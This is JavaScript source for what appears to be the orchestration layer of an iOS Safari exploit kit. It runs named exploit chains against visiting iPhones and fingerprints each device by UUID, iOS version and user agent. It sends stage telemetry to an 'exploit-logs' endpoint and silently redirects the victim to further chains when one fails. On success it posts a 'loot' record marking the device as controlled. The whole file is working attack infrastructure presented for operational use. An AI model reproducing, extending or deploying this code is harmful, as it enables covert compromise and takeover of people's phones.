/* Zaka chain orchestrator — unified stage telemetry + fallback ladder + loot.
 * Loaded by every chain entry (coruna / B9 / C10 / next-chain / xenith16).
 *
 * Why: each chain used to have its own logging dialect and its own (or no)
 * fallback. A device that died inside Stage2 of Coruna just went silent.
 * Here every chain reports the same stage vocabulary to /api/exploit-logs,
 * owns a watchdog, and can hand the device to the next chain in the ladder
 * without looping back.
 *
 * ES5 only — iOS Safari 13+ safe. No arrow functions, no let/const, no class.
 */
(function () {
  if (window.ZK) return;

  var K_TRIED = 'zk_tried_chain';
  var K_STAGE = 'zk_stage_ts';
  var MAX_JUMP = 4;

  var S = {
    chain: '',
    ver: '',
    next: [],
    timeouts: {},
    stageTs: {},
    okSeen: {},
    sent: 0,
    dead: false
  };

  /* ── storage ─────────────────────────────────────────────── */
  function lsGet(k) { try { return localStorage.getItem(k) || ''; } catch (e) { return ''; } }
  function lsSet(k, v) { try { localStorage.setItem(k, v); } catch (e) {} }
  function ssGet(k) { try { return sessionStorage.getItem(k) || ''; } catch (e) { return ''; } }
  function ssSet(k, v) { try { sessionStorage.setItem(k, v); } catch (e) {} }

  function ckGet(n) {
    try {
      var m = document.cookie.match(new RegExp('(?:^|; )' + n + '=([^;]*)'));
      return m ? decodeURIComponent(m[1]) : '';
    } catch (e) { return ''; }
  }

  function param(k) {
    try {
      var m = (location.search || '').match(new RegExp('[?&]' + k + '=([^&]*)'));
      return m ? decodeURIComponent(m[1]) : '';
    } catch (e) { return ''; }
  }

  /* ── identity (must match zk-reg.js so logs attach to the same device) ── */
  function dev() {
    var u = lsGet('zk_device_uuid') || lsGet('ds_uuid') || ckGet('ds_uuid');
    if (u && u.replace(/-/g, '').length >= 16) return u.replace(/-/g, '').toUpperCase();
    return '';
  }

  function iosVer() {
    try {
      var m = String(navigator.userAgent).match(/OS[ _](\d+)[._](\d+)(?:[._](\d+))?/);
      if (!m) return '';
      return m[1] + '.' + m[2] + (m[3] ? '.' + m[3] : '');
    } catch (e) { return ''; }
  }

  function apiBase() {
    var a = param('apiBase');
    if (a) return a.replace(/\/+$/, '');
    try { return location.origin || ''; } catch (e) { return ''; }
  }

  /* ── transport ───────────────────────────────────────────── */
  function post(path, obj, sync) {
    var body = '';
    try { body = JSON.stringify(obj); } catch (e) { return null; }
    try {
      var x = new XMLHttpRequest();
      x.open('POST', apiBase() + path, !sync);
      x.setRequestHeader('Content-Type', 'application/json');
      x.send(body);
      return x;
    } catch (e1) {
      try {
        if (navigator.sendBeacon) {
          navigator.sendBeacon(apiBase() + path, new Blob([body], { type: 'application/json' }));
        }
      } catch (e2) {}
      return null;
    }
  }

  /* level: log|warn|error ; phase: STAGE1 / STAGE2 / STAGE3 / LOADER / EXPLOIT / PAC / BOOT */
  function log(msg, lvl, phase, sync) {
    if (S.sent > 240) return;      // never let telemetry flood the page
    S.sent++;
    post('/api/exploit-logs', {
      device_uuid: dev(),
      chain: S.chain,
      logs: [{
        message: String(msg).slice(0, 900),
        level: lvl || 'log',
        phase: phase || 'EXPLOIT'
      }]
    }, !!sync);
  }

  function phaseOf(stage) {
    var s = String(stage || '').toLowerCase();
    if (s.indexOf('stage1') === 0) return 'STAGE1';
    if (s.indexOf('stage2') === 0) return 'STAGE2';
    if (s.indexOf('stage3') === 0) return 'STAGE3';
    if (s.indexOf('pac') === 0) return 'PAC';
    if (s.indexOf('payload') === 0) return 'EXPLOIT';
    if (s.indexOf('loader') === 0) return 'LOADER';
    if (s.indexOf('boot') === 0) return 'BOOT';
    return 'EXPLOIT';
  }

  /* ── fallback bookkeeping ────────────────────────────────── */
  /* A failed-chain memory must not outlive the visit — otherwise a device
     that comes back tomorrow would skip its fallback ladder entirely. */
  var TRIED_TTL = 30 * 60 * 1000;

  function triedList() {
    try {
      var raw = ssGet(K_TRIED) || '';
      if (!raw) return [];
      var o = JSON.parse(raw);
      if (!o || !o.a || !o.t) return [];
      if (Date.now() - o.t > TRIED_TTL) return [];
      return o.a;
    } catch (e) { return []; }
  }

  function markTried(name) {
    var a = triedList();
    var n = String(name || '').toLowerCase();
    if (!n) return;
    if (a.indexOf(n) === -1) a.push(n);
    try { ssSet(K_TRIED, JSON.stringify({ t: Date.now(), a: a })); } catch (e) {}
  }

  /* carry landing / channel params across a chain jump so attribution survives */
  function carryUrl(url) {
    var keep = ['visitor_key', 'vk', 'channelCode', 'channel', 'c', 'landing', 'apiBase', 'dbg', 'ch'];
    var extra = [];
    for (var i = 0; i < keep.length; i++) {
      var v = param(keep[i]);
      if (v) extra.push(keep[i] + '=' + encodeURIComponent(v));
    }
    if (!extra.length) return url;
    return url + (url.indexOf('?') >= 0 ? '&' : '?') + extra.join('&');
  }

  function jump(url, why, name) {
    if (S.dead) return;
    S.dead = true;
    markTried(name || '');
    log('[ZK] fallback -> ' + url + ' reason=' + why, 'warn', 'EXPLOIT', true);
    try { location.replace(carryUrl(url)); } catch (e) { try { location.href = carryUrl(url); } catch (e2) {} }
  }

  /* ── public API ──────────────────────────────────────────── */
  var ZK = {
    /* cfg: {chain, next:[{n,u}], timeouts:{stage1:75000}, ver} */
    init: function (cfg) {
      cfg = cfg || {};
      S.chain = String(cfg.chain || '').toLowerCase() || 'unknown';
      S.ver = String(cfg.ver || iosVer());
      S.next = cfg.next || [];
      S.timeouts = cfg.timeouts || { stage1: 90000, stage2: 60000, stage3: 90000 };
      markTried(S.chain);

      var from = param('zkfrom');
      if (from) log('[ZK] handoff from=' + from + ' to=' + S.chain, 'log', 'LOADER', true);

      log('[ZK] chain=' + S.chain + ' ver=' + S.ver + ' jump=' + (parseInt(param('zkjump') || '0', 10) || 0), 'log', 'LOADER');

      /* a chain that never says a word must not leave the device hanging:
         judge by "no stage activity at all", not by one specific stage */
      S.lastBeat = Date.now();
      setTimeout(function () {
        if (S.dead) return;
        if (Date.now() - S.lastBeat < 75000) return;
        ZK.fail('boot', 'no stage activity in 75s');
      }, 77000);

      window.addEventListener('error', function (e) {
        log('[ZK_JS_ERROR] ' + ((e && e.message) || 'err') + ' @' + ((e && e.filename) || '') + ':' + ((e && e.lineno) || ''), 'error', 'EXPLOIT');
      });
      window.addEventListener('unhandledrejection', function (e) {
        var r = '';
        try { r = (e && e.reason && (e.reason.message || e.reason)) || ''; } catch (x) {}
        log('[ZK_PROMISE_REJECT] ' + String(r).slice(0, 400), 'error', 'EXPLOIT');
      });
      window.addEventListener('pagehide', function () {
        log('[ZK_PAGEHIDE] chain=' + S.chain + ' alive=' + Math.round((Date.now() - (S.t0 || Date.now())) / 1000) + 's', 'log', 'EXPLOIT', true);
      });
      S.t0 = Date.now();
      return ZK;
    },

    /* stage('stage1','begin'|'ok'|'fail', msg) */
    stage: function (name, status, msg) {
      name = String(name || 'stage').toLowerCase();
      status = String(status || 'info').toLowerCase();
      var tag = '[' + S.chain.toUpperCase() + '] ' + name + ':' + status + (msg ? ' ' + msg : '');
      S.lastBeat = Date.now();
      log(tag, status === 'fail' ? 'error' : 'log', phaseOf(name), status === 'fail');
      if (status === 'begin') {
        var to = S.timeouts[name] || S.timeouts[name.replace(/[0-9]+$/, '')] || 0;
        S.stageTs[name] = Date.now();
        if (to) {
          (function (n, ms) {
            setTimeout(function () {
              if (S.okSeen[n] || S.dead) return;
              ZK.fail(n, 'watchdog timeout ' + ms + 'ms');
            }, ms);
          })(name, to);
        }
      } else if (status === 'ok') {
        S.okSeen[name] = 1;
      } else if (status === 'fail') {
        ZK.fail(name, msg || 'reported failure');
      }
      return ZK;
    },

    ok: function (name, msg) { return ZK.stage(name, 'ok', msg); },

    fail: function (name, why) {
      name = String(name || 'unknown');
      if (S.dead) return ZK;
      log('[' + S.chain.toUpperCase() + '] ' + name + ':fail ' + (why || ''), 'error', phaseOf(name), true);
      /* stage1 death is the classic silent killer — escalate immediately */
      ZK.next(name + ' failed: ' + (why || 'unknown'));
      return ZK;
    },

    /* a chain finished its exploit successfully -> flip is_controlled */
    loot: function (info) {
      var body = {
        result: 0,
        device_uuid: dev(),
        udid: dev(),
        ios_version: S.ver,
        chain: S.chain,
        device_model: navigator.platform || 'iPhone',
        user_agent: String(navigator.userAgent).slice(0, 300)
      };
      if (info && typeof info === 'object') {
        for (var k in info) { if (Object.prototype.hasOwnProperty.call(info, k)) body[k] = info[k]; }
      }
      log('[' + S.chain.toUpperCase() + '] loot:success', 'log', 'EXPLOIT', true);
      post('/coruna-loot', body, true);
      return ZK;
    },

    /* hand over to the next chain in the ladder, skipping anything already tried */
    next: function (why) {
      if (S.dead) return;
      var tried = triedList();
      var jumpN = parseInt(param('zkjump') || '0', 10) || 0;
      if (jumpN >= MAX_JUMP) {
        log('[ZK] jump limit reached (' + jumpN + '), stop ladder', 'error', 'EXPLOIT', true);
        S.dead = true;
        return;
      }
      for (var i = 0; i < S.next.length; i++) {
        var c = S.next[i];
        if (!c || !c.u) continue;
        if (tried.indexOf(String(c.n || '').toLowerCase()) !== -1) continue;
        S.dead = true;
        var u = c.u;
        u += (u.indexOf('?') >= 0 ? '&' : '?') + 'zkjump=' + (jumpN + 1) + '&zkfrom=' + encodeURIComponent(S.chain);
        markTried(c.n);
        log('[ZK] switch ' + S.chain + ' -> ' + c.n + ' | ' + why, 'warn', 'EXPLOIT', true);
        try { location.replace(carryUrl(u)); } catch (e) { try { location.href = carryUrl(u); } catch (e2) {} }
        return;
      }
      log('[ZK] no further chain available | ' + why, 'error', 'EXPLOIT', true);
      S.dead = true;
    },

    chain: function () { return S.chain; },
    ver: function () { return S.ver; },
    dev: dev,
    log: log
  };

  window.ZK = ZK;
})();
